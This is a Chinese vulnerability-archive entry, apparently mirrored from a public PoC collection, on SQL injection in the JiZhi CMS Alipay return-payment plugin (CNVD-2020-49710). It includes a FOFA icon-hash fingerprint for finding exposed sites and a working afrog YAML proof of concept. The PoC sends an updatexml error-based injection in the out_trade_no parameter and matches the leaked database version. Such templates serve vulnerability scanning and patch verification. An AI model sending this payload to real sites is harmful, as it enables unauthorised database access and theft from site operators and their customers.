---
title: 'CNVD-2020-49710: 极致CMS alipay_return_pay SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 极致CMS alipay return pay
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-49710.yaml
biupoc_url: https://poc.biu.life/ti/XF0BaMqjlf7eTyrPkC6rAmLQc-pKB2fvBgJztYlqWObQjt8vg4Kw-gJMjSAaUlfuZ8M-M8IkICgUlDdqWL5iyIpI4599MfUoqHgfAAQV4SyRu7qQ
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-49710
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS%20alipay_return_pay%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS/%E6%9E%81%E8%87%B4CMS_1.71_1.7_1.67%E7%89%88%E6%9C%ACsql%E6%B3%A8%E5%85%A5.md
- https://zone.ci/e/tags/?tagname=CNVD-2020-49710
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS/POC/%E6%9E%81%E8%87%B4CMS%201.71-1.80%20%E6%94%AF%E4%BB%98%E6%8F%92%E4%BB%B6SQL%E6%B3%A8%E5%85%A5.py?hash=6b2qz0V8
---

# CNVD-2020-49710: 极致CMS alipay_return_pay SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XF0BaMqjlf7eTyrPkC6rAmLQc-pKB2fvBgJztYlqWObQjt8vg4Kw-gJMjSAaUlfuZ8M-M8IkICgUlDdqWL5iyIpI4599MfUoqHgfAAQV4SyRu7qQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：极致CMS alipay return pay
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

极致CMS支付插件中存在SQL注入漏洞，通过漏洞可以获取数据库信息fofa: icon_hash="1657387632"

## PoC

```yaml
id: CNVD-2020-49710

info:
  name: 极致CMS alipay_return_pay SQL注入漏洞
  author: daffainfo
  severity: critical
  description: |-
    极致CMS支付插件中存在SQL注入漏洞，通过漏洞可以获取数据库信息 
    fofa: icon_hash="1657387632"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS%20alipay_return_pay%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
    - https://www.cnvd.org.cn/flaw/show/CNVD-2020-49710
  tags: cnvd,cnvd2020,xxunchi
  created: 2020/12/15

rules:
  r0:
    request:
      method: GET
      path: /mypay/alipay_return_pay?out_trade_no=1%27 and updatexml(1,concat(0x7e,(select version()),0x7e),1)--+"
    expression: r"~(.*?)~".bmatches(response.body) && response.body.bcontains(b'XPATH syntax error:') && response.body.bcontains(b'jz_orders')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2020-49710-极致cms-alipay-return-pay-sql注入漏洞.yaml`](../../pocs/2025/2025_cnvd-2020-49710-极致cms-alipay-return-pay-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2020/CNVD-2020-49710.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-49710
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS%20alipay_return_pay%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS/%E6%9E%81%E8%87%B4CMS_1.71_1.7_1.67%E7%89%88%E6%9C%ACsql%E6%B3%A8%E5%85%A5.md
- https://zone.ci/e/tags/?tagname=CNVD-2020-49710
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E6%9E%81%E8%87%B4CMS/POC/%E6%9E%81%E8%87%B4CMS%201.71-1.80%20%E6%94%AF%E4%BB%98%E6%8F%92%E4%BB%B6SQL%E6%B3%A8%E5%85%A5.py?hash=6b2qz0V8
